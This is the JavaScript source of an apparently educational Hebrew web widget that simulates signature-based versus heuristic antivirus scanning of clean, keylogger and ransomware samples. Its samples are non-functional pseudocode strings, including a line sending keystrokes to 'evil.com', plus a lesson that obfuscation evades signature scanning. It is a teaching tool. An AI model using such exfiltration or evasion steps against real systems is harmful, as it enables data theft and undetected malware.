(function() {
    const container = document.getElementById('deep-sim-av-container');
    if (!container) return;

    let state = {
        payload: {
            obfuscated: false,
            behavior: 'normal' // 'normal', 'keylogger', 'ransomware'
        },
        avState: {
            signatureEngine: true,
            heuristicEngine: true
        },
        scanResult: null // 'clean', 'sig_detected', 'heu_detected'
    };

    let dom = {};

    function init() {
        renderBaseUI();
        cacheDOM();
        bindEvents();
        updateUI();
    }

    function renderBaseUI() {
        container.innerHTML = `
            <div class="bg-slate-900 rounded-2xl shadow-2xl border border-slate-700 text-slate-200 font-sans p-6 overflow-hidden relative min-h-[600px] flex flex-col select-none">
                <style>
                    .glass-panel { background: rgba(30, 41, 59, 0.7); backdrop-filter: blur(10px); border: 1px solid rgba(255,255,255,0.1); }
                    
                    /* Toggles */
                    .av-toggle { display: flex; align-items: center; justify-content: space-between; padding: 12px; background: rgba(0,0,0,0.3); border: 1px solid #334155; border-radius: 8px; margin-bottom: 10px; cursor: pointer; transition: all 0.3s; }
                    .av-toggle.active { background: rgba(16, 185, 129, 0.1); border-color: #10b981; }
                    .av-toggle .switch { width: 40px; height: 20px; background: #475569; border-radius: 10px; position: relative; transition: background 0.3s; }
                    .av-toggle.active .switch { background: #10b981; }
                    .av-toggle .switch::after { content: ''; position: absolute; top: 2px; left: 2px; width: 16px; height: 16px; background: white; border-radius: 50%; transition: left 0.3s; }
                    .av-toggle.active .switch::after { left: 22px; }
                    
                    /* Code Block */
                    .payload-code { font-family: monospace; font-size: 13px; background: #000; padding: 15px; border-radius: 8px; border: 1px solid #334155; min-height: 120px; word-wrap: break-word; }
                    
                    .scanner-beam { height: 4px; background: #10b981; box-shadow: 0 0 10px #10b981; width: 100%; position: absolute; left: 0; top: -10px; opacity: 0; pointer-events: none; }
                    
                    @keyframes scanMotion {
                        0% { top: 0; opacity: 1; }
                        50% { top: 100%; opacity: 1; }
                        100% { top: 0; opacity: 0; }
                    }
                    
                    .anim-scan { animation: scanMotion 1.5s cubic-bezier(0.4, 0, 0.2, 1); }
                </style>

                <div class="flex justify-between items-center mb-6 border-b border-slate-700 pb-4 shrink-0">
                    <h3 class="text-2xl font-bold text-white flex items-center gap-3">
                        <i class="fas fa-shield-virus text-emerald-500"></i> אנטי-וירוס: חתימות לעומת יוריסטיקה
                    </h3>
                </div>

                <div class="flex-1 flex flex-col lg:flex-row gap-6 relative">
                    
                    <!-- Left: Payload Creator -->
                    <div class="lg:w-1/2 flex flex-col gap-4">
                        <div class="glass-panel p-5 rounded-xl border border-rose-900/50 flex-1 flex flex-col">
                            <h4 class="font-bold text-rose-400 mb-4 border-b border-slate-700 pb-2"><i class="fas fa-biohazard mr-2"></i> יצירת נוזקה (Malware Lab)</h4>
                            
                            <!-- Behavior Selection -->
                            <div class="mb-4">
                                <label class="text-xs text-slate-400 block mb-2 font-bold">1. בחר את התנהגות התוכנה (Behavior):</label>
                                <div class="flex gap-2">
                                    <button class="behavior-btn flex-1 py-2 bg-slate-800 border border-slate-600 rounded text-xs hover:bg-slate-700 transition-colors active" data-behavior="normal">תוכנה רגילה (Clean)</button>
                                    <button class="behavior-btn flex-1 py-2 bg-slate-800 border border-slate-600 rounded text-xs hover:bg-slate-700 transition-colors" data-behavior="keylogger">קיילוגר (Malicious)</button>
                                    <button class="behavior-btn flex-1 py-2 bg-slate-800 border border-slate-600 rounded text-xs hover:bg-slate-700 transition-colors" data-behavior="ransomware">כופרה (Malicious)</button>
                                </div>
                            </div>
                            
                            <!-- Obfuscation -->
                            <div class="mb-6">
                                <label class="text-xs text-slate-400 block mb-2 font-bold">2. טשטוש הקוד (Obfuscation / Packing):</label>
                                <label class="flex items-center gap-2 cursor-pointer bg-slate-800 p-2 rounded border border-slate-600 hover:bg-slate-700 transition-colors">
                                    <input type="checkbox" id="av-obfuscate-chk" class="w-4 h-4 accent-rose-500">
                                    <span class="text-sm">הפעל טשטוש (משנה את החתימה הסטטית)</span>
                                </label>
                            </div>
                            
                            <!-- Generated Code -->
                            <div class="mt-auto relative">
                                <label class="text-xs text-slate-400 block mb-1">הקוד הסופי שייבדק:</label>
                                <div id="av-payload-code" class="payload-code text-slate-300">
                                    // Code here
                                </div>
                            </div>
                            
                        </div>
                    </div>

                    <!-- Right: Antivirus Scanner -->
                    <div class="lg:w-1/2 flex flex-col gap-4">
                        <div class="glass-panel p-5 rounded-xl border border-emerald-900/50 flex-1 flex flex-col">
                            <h4 class="font-bold text-emerald-400 mb-4 border-b border-slate-700 pb-2"><i class="fas fa-search mr-2"></i> מנוע האנטי-וירוס</h4>
                            
                            <div class="text-sm text-slate-400 mb-4">הפעל או כבה את מנועי הסריקה:</div>
                            
                            <div class="av-toggle active" id="av-tg-sig" data-engine="sig">
                                <div>
                                    <div class="font-bold text-white flex items-center gap-2">סריקה מבוססת חתימות (Signature-based)</div>
                                    <div class="text-[10px] text-slate-400">משווה את הקובץ למאגר חתימות (Hash/Strings) מוכרות של וירוסים.</div>
                                </div>
                                <div class="switch"></div>
                            </div>
                            
                            <div class="av-toggle active" id="av-tg-heu" data-engine="heu">
                                <div>
                                    <div class="font-bold text-white flex items-center gap-2">סריקה יוריסטית (Heuristics / Behavior)</div>
                                    <div class="text-[10px] text-slate-400">מריץ את הקובץ בארגז חול (Sandbox) ובודק פעולות חשודות (למשל: הצפנת קבצים).</div>
                                </div>
                                <div class="switch"></div>
                            </div>
                            
                            <button id="av-btn-scan" class="mt-auto w-full py-3 bg-emerald-600 hover:bg-emerald-500 text-white rounded font-bold transition-all shadow-[0_0_15px_rgba(16,185,129,0.4)] flex items-center justify-center gap-2">
                                <i class="fas fa-radar"></i> בצע סריקה (Scan)
                            </button>
                            
                            <div class="relative mt-4">
                                <div id="av-scanner-beam" class="scanner-beam"></div>
                                <div id="av-scan-result" class="bg-black/50 border border-slate-600 rounded-lg p-4 text-center min-h-[80px] flex items-center justify-center font-bold">
                                    ממתין לסריקה...
                                </div>
                            </div>
                            
                        </div>
                    </div>
                    
                </div>
            </div>
        `;
    }

    function cacheDOM() {
        dom.behaviorBtns = document.querySelectorAll('.behavior-btn');
        dom.chkObfuscate = document.getElementById('av-obfuscate-chk');
        dom.payloadCode = document.getElementById('av-payload-code');
        
        dom.toggles = document.querySelectorAll('.av-toggle');
        dom.btnScan = document.getElementById('av-btn-scan');
        dom.scannerBeam = document.getElementById('av-scanner-beam');
        dom.scanResult = document.getElementById('av-scan-result');
    }

    function bindEvents() {
        dom.behaviorBtns.forEach(btn => {
            btn.addEventListener('click', () => {
                dom.behaviorBtns.forEach(b => {
                    b.classList.remove('bg-rose-900', 'border-rose-700', 'text-white', 'active');
                    b.classList.add('bg-slate-800', 'border-slate-600');
                });
                
                if (btn.dataset.behavior !== 'normal') {
                    btn.classList.add('bg-rose-900', 'border-rose-700', 'text-white', 'active');
                    btn.classList.remove('bg-slate-800', 'border-slate-600');
                } else {
                    btn.classList.add('bg-slate-600', 'border-slate-400', 'active');
                }
                
                state.payload.behavior = btn.dataset.behavior;
                updatePayloadCode();
                resetResult();
            });
        });
        
        dom.chkObfuscate.addEventListener('change', (e) => {
            state.payload.obfuscated = e.target.checked;
            updatePayloadCode();
            resetResult();
        });
        
        dom.toggles.forEach(t => {
            t.addEventListener('click', () => {
                const engine = t.dataset.engine;
                if (engine === 'sig') {
                    state.avState.signatureEngine = !state.avState.signatureEngine;
                    if(state.avState.signatureEngine) t.classList.add('active');
                    else t.classList.remove('active');
                } else {
                    state.avState.heuristicEngine = !state.avState.heuristicEngine;
                    if(state.avState.heuristicEngine) t.classList.add('active');
                    else t.classList.remove('active');
                }
                resetResult();
            });
        });
        
        dom.btnScan.addEventListener('click', runScan);
    }
    
    function resetResult() {
        dom.scanResult.innerHTML = "ממתין לסריקה...";
        dom.scanResult.className = "bg-black/50 border border-slate-600 rounded-lg p-4 text-center min-h-[80px] flex items-center justify-center font-bold mt-4";
    }

    function updatePayloadCode() {
        let code = "";
        
        if (state.payload.behavior === 'normal') {
            code = `function main() {\n  console.log("Hello, World!");\n  openWindow("Welcome");\n}`;
        } else if (state.payload.behavior === 'keylogger') {
            code = `function main() {\n  <span class="text-rose-400 font-bold">hookKeyboard();</span>\n  <span class="text-rose-400 font-bold">sendDataTo("http://evil.com/log");</span>\n}`;
        } else if (state.payload.behavior === 'ransomware') {
            code = `function main() {\n  <span class="text-rose-400 font-bold">var files = getFileSystem();</span>\n  <span class="text-rose-400 font-bold">AES_Encrypt(files);</span>\n  <span class="text-rose-400 font-bold">deleteBackups();</span>\n}`;
        }
        
        if (state.payload.obfuscated) {
            // Obfuscate the code visually
            // Convert to hex-like string and eval()
            let rawHex = "";
            for(let i=0; i<30; i++) rawHex += Math.floor(Math.random()*16).toString(16) + (i%5==0?"\\x":"");
            
            code = `<span class="text-amber-400">// Packed & Obfuscated</span>\nvar _0x1a2b = [\\x${rawHex}..];\n<span class="text-fuchsia-400 font-bold">eval</span>(decode(_0x1a2b));`;
        }
        
        // Add hash
        let hash = state.payload.obfuscated ? "9a4f... (Unknown)" : (state.payload.behavior !== 'normal' ? "e3b0... (KNOWN MALWARE)" : "1c2f... (Safe)");
        
        dom.payloadCode.innerHTML = `${code}\n\n<span class="text-slate-500">File Hash (Signature): ${hash}</span>`;
    }
    
    function runScan() {
        dom.btnScan.disabled = true;
        dom.btnScan.classList.add('opacity-50');
        
        resetResult();
        dom.scanResult.innerHTML = "<div class='flex flex-col items-center'><i class='fas fa-sync fa-spin text-emerald-400 text-2xl mb-2'></i> סורק...</div>";
        
        // Animation
        dom.scannerBeam.classList.remove('anim-scan');
        void dom.scannerBeam.offsetWidth; // trigger reflow
        dom.scannerBeam.classList.add('anim-scan');
        
        setTimeout(() => {
            evaluateScan();
            dom.btnScan.disabled = false;
            dom.btnScan.classList.remove('opacity-50');
        }, 1500);
    }
    
    function evaluateScan() {
        let detectedBy = null;
        let reason = "";
        
        // 1. Check Signatures
        if (state.avState.signatureEngine) {
            if (state.payload.behavior !== 'normal' && !state.payload.obfuscated) {
                detectedBy = 'Signature';
                reason = "חתימת הקובץ (Hash) תואמת לנוזקה מוכרת במסד הנתונים.";
            }
        }
        
        // 2. Check Heuristics (if not already caught by sig)
        if (!detectedBy && state.avState.heuristicEngine) {
            if (state.payload.behavior !== 'normal') {
                detectedBy = 'Heuristics';
                reason = `הקובץ ניסה לבצע פעולה חשודה בארגז החול (${state.payload.behavior === 'keylogger' ? 'האזנה למקלדת' : 'הצפנת קבצים המונית'}).`;
            }
        }
        
        // Output result
        if (detectedBy) {
            dom.scanResult.innerHTML = `<div class="text-rose-500 text-xl mb-1"><i class="fas fa-radiation-alt"></i> זוהתה נוזקה!</div><div class="text-sm text-rose-300">נבלם על ידי מנוע: <strong>${detectedBy}</strong></div><div class="text-xs text-slate-300 mt-2 font-normal">${reason}</div>`;
            dom.scanResult.className = "bg-rose-900/30 border border-rose-700 rounded-lg p-4 text-center min-h-[80px] flex flex-col items-center justify-center font-bold mt-4 shadow-[0_0_15px_rgba(225,29,72,0.3)]";
        } else {
            // Is it actually malware that bypassed?
            if (state.payload.behavior !== 'normal') {
                 dom.scanResult.innerHTML = `<div class="text-amber-500 text-xl mb-1"><i class="fas fa-exclamation-circle"></i> האנטי-וירוס נעקף!</div><div class="text-sm text-slate-300 font-normal">הקובץ הוגדר כ"נקי" למרות שהוא נוזקה. <strong>(FUD - Fully Undetectable)</strong></div>`;
                 dom.scanResult.className = "bg-amber-900/30 border border-amber-700 rounded-lg p-4 text-center min-h-[80px] flex flex-col items-center justify-center font-bold mt-4 shadow-[0_0_15px_rgba(245,158,11,0.3)]";
            } else {
                 dom.scanResult.innerHTML = `<div class="text-emerald-500 text-xl mb-1"><i class="fas fa-check-circle"></i> הקובץ נקי</div><div class="text-sm text-slate-300 font-normal">לא זוהו איומים.</div>`;
                 dom.scanResult.className = "bg-emerald-900/30 border border-emerald-700 rounded-lg p-4 text-center min-h-[80px] flex flex-col items-center justify-center font-bold mt-4";
            }
        }
    }

    init();
    
    // Initial UI state setup for normal/clean
    dom.behaviorBtns[0].classList.add('bg-slate-600', 'border-slate-400', 'active');
    updatePayloadCode();
})();
